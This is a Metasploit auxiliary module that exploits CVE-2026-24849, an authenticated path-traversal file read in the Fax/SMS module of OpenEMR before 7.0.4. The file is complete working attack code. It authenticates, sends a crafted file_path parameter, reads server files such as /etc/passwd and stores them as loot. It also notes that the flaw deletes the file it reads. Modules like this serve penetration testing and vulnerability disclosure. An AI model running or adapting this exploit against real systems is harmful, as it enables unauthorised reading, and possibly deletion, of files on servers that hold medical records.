##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 7.0.4 Authenticated Arbitrary File Read',
        'Description' => %q{
          Authenticated arbitrary file read (path traversal, CWE-22) in the
          Fax/SMS (EtherFax) module of OpenEMR prior to 7.0.4 (CVE-2026-24849).
          EtherFaxActions::disposeDoc() takes the caller-supplied 'file_path'
          request parameter, checks file_exists(), and passes it straight to
          readfile() with no path canonicalization, allow-listing, or
          authorization check beyond holding a valid session. Any authenticated
          user can read arbitrary server-side files as the web-server user.
          The Fax/SMS module must be enabled with EtherFax (or RingCentral) as
          the provider. Note that disposeDoc() unlinks the target file after
          reading it, so prefer root-owned files whose parent directory is not
          web-writable (e.g. /etc/passwd).
        },
        'Author' => [
          'doany1',            # Original PoC author (CVE-2026-24849)
          'Rezwanul Haque',    # Module analysis
          'AMENDER'            # Module author
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-24849']
        ],
        'DisclosureDate' => 'Jan 15, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options([
      OptString.new('TARGETURI', [true, 'Base path to the OpenEMR installation', '/']),
      OptString.new('USERNAME', [true, 'OpenEMR username to authenticate with', 'admin']),
      OptString.new('PASSWORD', [false, 'OpenEMR password to authenticate with', '']),
      OptString.new('SITE', [true, 'OpenEMR site identifier', 'default']),
      OptString.new('TARGETFILE', [true, 'Absolute path of the server-side file to read', '/etc/passwd'])
    ])
  end

  # Seed a PHP session by visiting the login screen and grab the CSRF token if
  # the form exposes one. Returns [cookies, csrf_token].
  def seed_session
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    return [nil, nil] unless res

    body = res.body.to_s
    csrf = body[/name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/im, 1]
    csrf ||= body[/value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/im, 1]

    [res.get_cookies, csrf]
  end

  # Authenticate. Returns finalized cookies on success, nil on failure.
  #
  # The POST to main_screen.php is what establishes the authenticated session;
  # its response redirects to main/tabs/main.php?token_main=... We intentionally
  # do NOT follow that redirect: a tokenless GET of tabs/main.php makes OpenEMR
  # treat the hit as a session reset, clearing the cookie and bouncing to
  # login_screen.php?error=1 (which then breaks the subsequent file read). The
  # session cookie returned by the POST is already authenticated.
  def login(cookies, csrf)
    vars_post = {
      'new_login_session_management' => '1',
      'authProvider' => 'Default',
      'authUser' => datastore['USERNAME'],
      'clearPass' => datastore['PASSWORD'].to_s,
      'languageChoice' => '1'
    }
    vars_post['csrf_token_form'] = csrf if csrf

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'headers' => {
        'Referer' => normalize_uri(target_uri.path, 'interface', 'login', 'login.php') + "?site=#{datastore['SITE']}"
      },
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => vars_post
    )

    unless res
      print_error('No response to login request')
      return nil
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    # Detect explicit login failure (never by status code alone).
    if location.include?('login_screen.php') || location.include?('error=1') ||
       body.include?('login_screen.php') || body.include?('error=1')
      print_error('Authentication failed (redirected back to login screen)')
      return nil
    end

    # Refresh the cookie jar; the PHP session id rotates on login.
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.nil? || new_cookies.empty?
    cookies
  end

  def run
    cookies, csrf = seed_session
    if cookies.nil?
      print_error('Could not reach the OpenEMR login screen')
      return
    end

    print_status("Authenticating as '#{datastore['USERNAME']}' on site '#{datastore['SITE']}'")
    cookies = login(cookies, csrf)
    return if cookies.nil?

    print_good('Authenticated successfully')

    target_file = datastore['TARGETFILE']
    print_status("Requesting arbitrary file read of '#{target_file}'")

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(
        target_uri.path, 'interface', 'modules', 'custom_modules',
        'oe-module-faxsms', 'index.php'
      ),
      'cookie' => cookies,
      'vars_get' => {
        'site' => datastore['SITE'],
        'type' => 'fax',
        '_ACTION_COMMAND' => 'disposeDocument',
        'file_path' => target_file,
        'action' => 'download'
      }
    )

    unless res
      print_error('No response to the file-read request')
      return
    end

    body = res.body.to_s

    unless body.include?('root:x:0:0')
      fail_markers = [
        'login_screen.php?error=1',
        'login_screen.php',
        'Problem with download',
        'Site ID is missing'
      ]
      hit = fail_markers.find { |m| body.include?(m) }
      if hit
        print_error("File read failed (response contained failure marker: '#{hit}')")
      else
        print_error('File read did not return the expected confirmation content')
      end
      return
    end

    print_good("Arbitrary file read confirmed for #{target_file}")
    print_line(body.strip)

    path = store_loot(
      'openemr.file',
      'text/plain',
      rhost,
      body,
      ::File.basename(target_file),
      "OpenEMR CVE-2026-24849 arbitrary file read: #{target_file}"
    )
    print_good("File contents stored in: #{path}")
  end
end
